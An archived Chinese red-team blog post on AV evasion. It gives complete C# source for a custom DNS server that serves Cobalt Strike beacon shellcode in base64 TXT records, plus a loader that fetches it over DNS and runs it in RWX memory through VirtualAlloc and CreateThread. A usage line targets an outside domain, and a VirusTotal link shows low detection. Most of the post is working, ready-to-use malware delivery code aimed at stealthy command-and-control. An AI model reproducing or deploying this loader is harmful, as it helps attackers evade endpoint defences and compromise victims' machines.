---
title: C#免杀之自实现DNS服务器传输shellcode | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/csharp-dns-server-shellcode
published_at: '2021-01-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- shellcode
- .NET
- dns
summary: 程序设计 因为dns为递归查询，所以dns的数据最终会被我们的vps接收。而对比cs的dns传输，我们需要设计一个传输规范，规定哪部分为command，哪部分为data。
license: 版权归原作者所有
content_hash: sha256:cee573c235083dca324ae6afeddfd2bf9cab39a01ea3a36b212dbd0ea9625fac
---

> **原文标题**：C#免杀之自实现DNS服务器传输shellcode | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/csharp-dns-server-shellcode>
> **发布日期**：2021-01-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# C#免杀之自实现DNS服务器传输shellcode

程序设计 因为dns为递归查询，所以dns的数据最终会被我们的vps接收。而对比cs的dns传输，我们需要设计一个传输规范，规定哪部分为command，哪部分为data。

Y4er2021年1月14日4 分钟阅读

[#shellcode](/tags/shellcode/)[#.NET](/tags/.NET/)[#dns](/tags/dns/)

文章目录

[程序设计](#程序设计)[代码实现](#代码实现)[思考](#思考)

相比于http协议，dns协议有着更好的隐蔽性。类比cs的dns beacon，我们可以自己实现一个dns服务器来传输shellcode。C#拥有一个优秀的第三方库`ARSoft.Tools.Net`。我们可以使用他来进行dns查询和自建dns服务器。

## 程序设计

因为dns为递归查询，所以dns的数据最终会被我们的vps接收。而对比cs的dns传输，我们需要设计一个传输规范，规定哪部分为command，哪部分为data。

我所需要的只是一个传输隧道，而dns server只需要发送cs的bin数据包过来就可以。

设计一个流程图

![image.png](./images/01.webp)

## 代码实现

新建一个.net4.0的控制台项目，安装ARSoft.Tools.Net，因为.net版本问题，我们需要安装低版本的ARSoft.Tools.Net。

![image.png](./images/02.webp)

实现一个dns server

```csharp
using ARSoft.Tools.Net.Dns;
using System;
using System.IO;
using System.Linq;
using System.Net;

namespace SharpDNS
{
    class Program
    {
        static Byte[] bytes;
        static void Main(string[] args)
        {
            if (args.Length<1)
            {
                Console.WriteLine("SharpDNS.exe beacon.bin");
                return;
            }
            bytes = ReadBeacon(args[0]);

            using (DnsServer server = new DnsServer(IPAddress.Any, 10, 10, ProcessQuery))
            {
                server.Start();
                Console.WriteLine("Dns Server Start.");
                Console.ReadLine();
            }
        }

        static DnsMessageBase ProcessQuery(DnsMessageBase message, IPAddress clientAddress, System.Net.Sockets.ProtocolType protocol)
        {
            message.IsQuery = false;
            DnsMessage query = message as DnsMessage;

            string domain = query.Questions[0].Name;
            // length.dns.test.local
            // r.500.200.dns.test.local
            string[] sp = domain.Split('.');
            string command = sp[0];

            if (command.Equals("length"))
            {
                Console.WriteLine("Contains Length");

                query.AnswerRecords.Add(new TxtRecord(domain, 0, bytes.Length.ToString()));
                message.ReturnCode = ReturnCode.NoError;
                return message;
            }
            if (command.Equals("r"))
            {

                Console.WriteLine(domain);
                try
                {
                    int hasReceive = int.Parse(sp[1]);
                    int requireReceive = int.Parse(sp[2]);
                    Console.WriteLine("hasReceive length:{0},require reveive byte length:{1}", hasReceive, requireReceive);
                    Byte[] sendByte = bytes.Skip(hasReceive).Take(requireReceive).ToArray();
                    string sendString = Convert.ToBase64String(sendByte);
                    Console.WriteLine(sendString);
                    query.AnswerRecords.Add(new TxtRecord(domain, 0, sendString));
                }
                catch (Exception e)
                {
                    Console.WriteLine(e.Message);
                }
                message.ReturnCode = ReturnCode.NoError;
                return message;
            }
            message.ReturnCode = ReturnCode.Refused;
            return message;
        }
        static Byte[] ReadBeacon(string path)
        {
            Byte[] b = File.ReadAllBytes(path);
            Console.WriteLine("ReadBeacon File Length:{0}", b.Length);
            return b;
        }
    }
}
```

![image.png](./images/03.webp)

生成beancon.bin shellcode

使用nslookup可以看到成功处理了我们的dns请求。

![image.png](./images/04.webp)

wireshark抓到的包也成功返回了正确的beacon shellcode 长度。

然后在看下`r.0.200.dns.test.local`的数据

![image.png](./images/05.webp)

也正确接收到了base64的分片shellcode。接下来看client的代码。

```csharp
using ARSoft.Tools.Net.Dns;
using System;
using System.Collections.Generic;
using System.Net;
using System.Runtime.InteropServices;

namespace DnsLoader
{
    class Program
    {
        static string dns;
        static void Main(string[] args)
        {
            string domain = args[0];
            dns = args[1];
            long len = QueryLength(domain);
            int requireReceive = int.Parse(args[2]);

            List<byte> bytes = new List<byte> { };
            for (int i = 0; i < len; i++)
            {
                int hasReceive = bytes.Count;
                if (hasReceive == len)
                {
                    Console.WriteLine("接收完毕");
                    break;
                }
                string rev = ClientQuery("r." + hasReceive.ToString() + "." + requireReceive.ToString() + "." + domain);
                if (rev.Equals(null))
                {
                    Console.WriteLine("dns 查询错误");
                    return;
                }
                byte[] b = Convert.FromBase64String(rev);
                bytes.AddRange(b);
                //Console.WriteLine(rev);
            }

            Console.WriteLine(bytes.Count);
            if (bytes.Count != 0)
            {
                inject(bytes.ToArray());
            }
        }

        public static long QueryLength(string domain)
        {
            long len = 0;
            string l = ClientQuery("length." + domain);
            bool success = Int64.TryParse(l, out len);
            if (success)
            {
                return len;
            }
            else
            {
                return 0;
            }
        }

        public static String ClientQuery(string domain)
        {
            List<IPAddress> dnss = new List<IPAddress> { };
            dnss.AddRange(Dns.GetHostAddresses(dns));
            var dnsClient = new DnsClient(dnss, 60);
            DnsMessage dnsMessage = dnsClient.Resolve(domain, RecordType.Txt);
            if ((dnsMessage == null) || ((dnsMessage.ReturnCode != ReturnCode.NoError) && (dnsMessage.ReturnCode != ReturnCode.NxDomain)))
            {
                Console.WriteLine("DNS request failed");
                return null;
            }
            else
            {
                foreach (DnsRecordBase dnsRecord in dnsMessage.AnswerRecords)
                {
                    TxtRecord txtRecord = dnsRecord as TxtRecord;
                    if (txtRecord != null)
                    {
                        return txtRecord.TextData.ToString();
                    }
                }
                return null;
            }
        }

        [DllImport("kernel32")]
        private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr, UInt32 size, UInt32 flAllocationType, UInt32 flProtect);
        [DllImport("kernel32")]
        private static extern IntPtr CreateThread(UInt32 lpThreadAttributes, UInt32 dwStackSize, UInt32 lpStartAddress, IntPtr param, UInt32 dwCreationFlags, ref UInt32 lpThreadId);
        [DllImport("kernel32")]
        private static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);
        public static void inject(Byte[] buffer)
        {
            UInt32 MEM_COMMIT = 0x1000;
            UInt32 PAGE_EXECUTE_READWRITE = 0x40;
            UInt32 funcAddr = VirtualAlloc(0x0000, (UInt32)buffer.Length, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            Marshal.Copy(buffer, 0x0000, (IntPtr)(funcAddr), buffer.Length);
            IntPtr hThread = IntPtr.Zero;
            UInt32 threadId = 0x0000;
            IntPtr pinfo = IntPtr.Zero;
            hThread = CreateThread(0x0000, 0x0000, funcAddr, pinfo, 0x0000, ref threadId);
            WaitForSingleObject(hThread, 0xffffffff);
        }
    }
}
```

![image.png](./images/06.webp)

成功拿到beacon。

![image.png](./images/07.webp)

注意的是dns的txt解析一次不能传输太多，我测试的时候用的2000没什么问题。

```
DnsLoader.exe cdn.jdcdn.ga dns.jdcdn.ga 2000
```

dns的解析记录这么设置

![image.png](./images/08.webp)

[vt查杀结果点我](https://www.virustotal.com/gui/file-analysis/ZmM1ZmE4YTZlYTJkYmExMTc4MzkyMjlhNjNlMzcxNDc6MTYwOTA1MzcyMA==/detection)

![image.png](./images/09.webp)

## 思考

1. 通过别的协议是否更加隐蔽？
2. 传输的只是shellcode，和分离免杀没区别，关键怎么绕过VirtualAlloc等api调用。
3. 抠出来cs的功能一点点自己实现。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Blockdlls 防止EDR的DLL注入我的恶意进程**](/posts/blockdlls/)

[下一篇 →**Kerberos Bronze Bit Attack 绕过约束委派限制**](/posts/kerberos-bronze-bit-attack/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年2月25日3 分钟阅读

## [从dotnet源码看文件上传绕waf](/posts/fileupload-bypass-with-dotnet/)

前言 看了赛博群的《从commons-fileupload源码看文件上传绕waf》，文末提到了dotnet也有这种问题，于是看了下dotnet的源码。

[#.NET](/tags/.NET/)[#bypass](/tags/bypass/)[#waf](/tags/waf/)[#fileupload](/tags/fileupload/)

[→](/posts/fileupload-bypass-with-dotnet/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年3月26日5 分钟阅读

## [使用C#开发IIS模块后门](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

iis后门的两种形式 根据微软的文档，iis开发功能分为两种，分别是IIS module和IIS handler，即IIS模块和IIS处理程序。

[#开发](/tags/%E5%BC%80%E5%8F%91/)[#后门](/tags/%E5%90%8E%E9%97%A8/)[#.NET](/tags/.NET/)[#backdoor](/tags/backdoor/)

[→](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年3月11日8 分钟阅读

## [使用C#进行直接系统调用syscall](/posts/using-csharp-to-syscall/)

最近看了很多关于syscall的文章，国外大多数安全研究员使用syscall来绕过edr的hook，使用的语言也五花八门，而我c系列的语言只会一点c#，所以我就用C#来简单实现一个syscall。

[#.NET](/tags/.NET/)[#syscall](/tags/syscall/)

[→](/posts/using-csharp-to-syscall/)
